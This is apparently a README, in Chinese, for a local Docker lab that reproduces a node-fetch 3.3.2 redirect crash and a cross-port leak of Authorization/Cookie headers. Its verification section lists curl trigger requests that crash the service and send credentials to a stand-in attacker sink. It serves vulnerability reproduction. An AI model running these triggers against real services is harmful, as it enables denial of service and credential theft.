# node-fetch 3.3.2 —— CVE-2022-51037 复现环境（含扩展候选 CVE-2026-146588）

最小复现镜像（`role=repro`）：Node.js v22.24.0 + 未打补丁的 **node-fetch 3.3.2**
（`src/index.js` / `src/request.js` / `src/utils/is.js`）。

- 种子 **CVE-2022-51037**：node-fetch 跟随 HTTP 重定向时，若 `Location` URL 带内嵌凭据
  （`http://user:pass@host/`），会在 `request_.on('response')` 事件回调里同步抛出
  `TypeError: ... is an url with embedded credentials.`，调用方 `try/catch` 接不住，Node.js 进程
  以退出码 1 崩溃（CWE-248）。
- 扩展候选 **CVE-2026-146588**（发现自 CVE-2022-51037）：重定向时敏感头剥离判断
  `isDomainOrSubdomain()` 只比较 hostname、忽略端口，于是「同主机不同端口」（不同 origin）的重定向
  不会剥离 `authorization`/`cookie` 等敏感头。

镜像内 `/app/server.js` 是最小演示外壳：
- `GET /fetch?url=<url>&redirect=follow|manual|error` —— `try { await fetch(target, {redirect}) } catch {}`
  （种子路径）
- `GET /proxy?url=<url>&redirect=follow|manual|error` —— 额外转发调用方的 `Authorization`/`Cookie`
  （扩展候选路径）
- `GET /healthz` —— 返回 `pid` / `crashes` / `last_crash`

`/app/redirector.mjs` 是「攻击者服务器」的本地替身：`0.0.0.0:9090` 提供 `/ok`、`/safe-redirect`、
`/cred-redirect`、`/chain-redirect`、`/cross-port-redirect`、`/cross-host-redirect`；`0.0.0.0:9091`
是回显所有请求头的 header sink（`127.0.0.2:9091` 也落到同一 sink，用于跨主机对照）。
supervisor 在演示服务崩溃后 200ms 重启它（崩溃由子进程退出码 1 与 pid 变化证明）。

详细报告：`REPORT-CVE-2022-51037.md`、`REPORT-CVE-2026-146588.md`；
扩展检索候选文档：`docs/CVE-2022-51037-nvd-candidates.md`。

## 镜像与 tar

- 镜像：`node-fetch:3.3.2`（digest `sha256:ded03db71cc30f0396e66475b6a4222a340c310fdcf9914bb64904d6ec73493c`）
- 外部 tar：交付在交付目录之外的 `/home/wsl/chat/docker_tar/`（文件 `node-fetch_3.3.2.tar`；
  `sha256` / 字节数以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，不依赖 `.tar.sha256`）
- 校验与导入：

```bash
sha256sum /home/wsl/chat/docker_tar/node-fetch_3.3.2.tar   # 对比 MANIFEST.json 的 tar_sha256
docker load -i /home/wsl/chat/docker_tar/node-fetch_3.3.2.tar
docker images | grep node-fetch        # 应见 node-fetch:3.3.2
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：240314410（单阶段 `node:22-slim` + `npm install`，保留 npm/corepack/node 头文件、
  npm 缓存与各包完整目录）
- after_bytes：139299131（多阶段 + `scratch` 运行时：build 阶段从固定 tarball 离线装配
  `node_modules`，运行时只带 `node` 二进制与共享库）
- methods：`multi-stage-build`、`scratch-runtime-base`、`offline-tarball-deps`、
  `prune-node-modules-docs`、`drop-npm-corepack-node-headers`、`copy-chown-no-extra-layer`
- 瘦身后已在最终镜像（同一 digest）上重跑 `repro-verify.sh` 与 `verify-image.sh`，
  `slimming.verified_digest` = 镜像 digest

## 启动

```bash
# 固定宿主端口（只绑 127.0.0.1）：
docker run -d --name nf-51037-env -p 127.0.0.1:32973:8080 node-fetch:3.3.2
docker port nf-51037-env

# 或者用随机端口（-P 每次重新分配宿主端口，必须现查）：
docker run -itdP --name nf-51037 node-fetch:3.3.2
docker port nf-51037 8080/tcp
```

- 容器内 `8080` = 演示服务（`/app/server.js`），`127.0.0.1:9090` = redirector 替身，
  `0.0.0.0:9091` = header sink（容器内不对外发布）
- 端点：`GET /`、`GET /healthz`、`GET /fetch?...`、`GET /proxy?...`
- 无默认凭据（服务本身没有认证）；无需任何特权：不使用 `--privileged` / `--cap-add` / `--device` /
  `--network host`
- 运行用户 `USER 1000:1000`；镜像内无 npm、无 shell（scratch rootfs，只带 node 二进制与共享库）
- **`-P` 会把端口发布到宿主所有接口**：本镜像仅为漏洞复现用途，服务无认证且可被利用触发崩溃/泄漏头，
  严禁暴露到公网或不可信网络；本地复现请用 `-p 127.0.0.1:<端口>:8080`

## 一键验证

```bash
cd /home/wsl/chat/node-fetch_3.3.2
KIT=/home/wsl/yixuan_skills/vul/kit
P=$(docker port nf-51037-env 8080/tcp | head -1 | sed 's/.*://')   # 若用 -p 127.0.0.1:32973:8080 则 P=32973

# 0) 服务身份
curl -s --noproxy '*' http://127.0.0.1:$P/healthz
#    {"ok":true,"service":"node-fetch-redirect-demo","node_fetch":"3.3.2",...,"pid":N,"crashes":C}

# —— 种子 CVE-2022-51037 ——
# 1) 对照：普通 200 与正常重定向都不崩
curl -s --noproxy '*' "http://127.0.0.1:$P/fetch?url=http%3A%2F%2F127.0.0.1%3A9090%2Fok"
curl -s --noproxy '*' "http://127.0.0.1:$P/fetch?url=http%3A%2F%2F127.0.0.1%3A9090%2Fsafe-redirect"
# 2) 对照：redirect=manual 时带凭据 Location 只是被原样返回，不崩
curl -s --noproxy '*' "http://127.0.0.1:$P/fetch?url=http%3A%2F%2F127.0.0.1%3A9090%2Fcred-redirect&redirect=manual"
# 3) 触发：默认 follow，连接被断开（curl: (52) Empty reply），/healthz 的 pid 变化、crashes +1
curl -sS --noproxy '*' "http://127.0.0.1:$P/fetch?url=http%3A%2F%2F127.0.0.1%3A9090%2Fcred-redirect"
curl -s --noproxy '*' http://127.0.0.1:$P/healthz

# —— 扩展候选 CVE-2026-146588 ——
# 4) 对照：跨主机重定向被正确剥离（sink 里没有 authorization/cookie）
curl -s --noproxy '*' -H "Authorization: Bearer demo-token" -H "Cookie: session=demo" \
  "http://127.0.0.1:$P/proxy?url=http%3A%2F%2F127.0.0.1%3A9090%2Fcross-host-redirect"
# 5) 触发：跨端口重定向仍带着 Authorization/Cookie 到达 sink
curl -s --noproxy '*' -H "Authorization: Bearer demo-token" -H "Cookie: session=demo" \
  "http://127.0.0.1:$P/proxy?url=http%3A%2F%2F127.0.0.1%3A9090%2Fcross-port-redirect"

# 6) 严格验证（抓包 + nonce 绑定 + 回写 MANIFEST）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2022-51037.py --target "http://127.0.0.1:$P" \
     --cve CVE-2022-51037 --capture-port "$P" --update-manifest
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-146588.py --target "http://127.0.0.1:$P" \
     --cve CVE-2026-146588 --capture-port "$P" --update-manifest
```

## 已知现象

- 触发请求没有 HTTP 响应（连接被进程崩溃断开），curl 显示 `(52) Empty reply from server`，属预期。
- supervisor 会在 200ms 后重启演示服务，所以 `/healthz` 在触发后的极短时间内可能连接被拒，
  随后恢复并显示新的 `pid` 与递增的 `crashes`。
- `crashes` 是容器内 `/app/crashes.log` 的累计行数，会随每次 PoC 运行增长；比较差值即可。
- 容器内 `9090`/`9091` 的流量是回环流量，不会出现在宿主抓包里；抓包证据覆盖的是宿主→8080 的请求/响应。

## 这个环境不展示什么（边界）

- 只实测 node-fetch **3.3.2**；3.0.0–3.3.1 与 4.0.0-beta.1–4.0.0-beta.4 未逐版本复测。
- 演示服务仅暴露通用 URL 抓取/代理端点；真实应用可能把 `fetch` 用于任意业务 URL。
- redirector 与 sink 是容器内替身，不是外部攻击服务器；未做外部网络场景；跨主机对照用 `127.0.0.2` 模拟。
- 未覆盖 HTTPS 端口差异、`www-authenticate`、`cookie2`，也未测 `Location` 其它非法形态（如 `file://`）。
- 扩展候选 CVE-2026-146588 在 NVD 记录状态为 `Awaiting Analysis`，公告描述只作数据引用，结论以实测为准。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2022-51037 | PASS | 130 | evidence/CVE-2022-51037.pcap | poc/cve-2022-51037.py | REPORT-CVE-2022-51037.md | node-fetch 3.3.2 uncaught TypeError 'url with embedded credentials' in fetch() redirect listener: follow of Location http://user:pass@... dropped the HTTP reply, child exited code=1 (pid 37->45->53, crashes 2->3->4); chain redirect also crashed; controls (plain 200, benign redirect, redirect=manual) left pid=37 crashes=2 |
| CVE-2026-146588 | PASS | 40 | evidence/CVE-2026-146588.pcap | poc/cve-2026-146588.py | REPORT-CVE-2026-146588.md | node-fetch 3.3.2 isDomainOrSubdomain() ignores the port: redirect 127.0.0.1:9090 -> 127.0.0.1:9091/sink kept Authorization/Cookie and the sink echoed them (auth=Bearer session-token-RV-052a59225f206f93d4424457, cookie=session=RV-052a59225f206f93d4424457); cross-host redirect to 127.0.0.2:9091 stripped both; direct fetch delivered both (sanity) |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
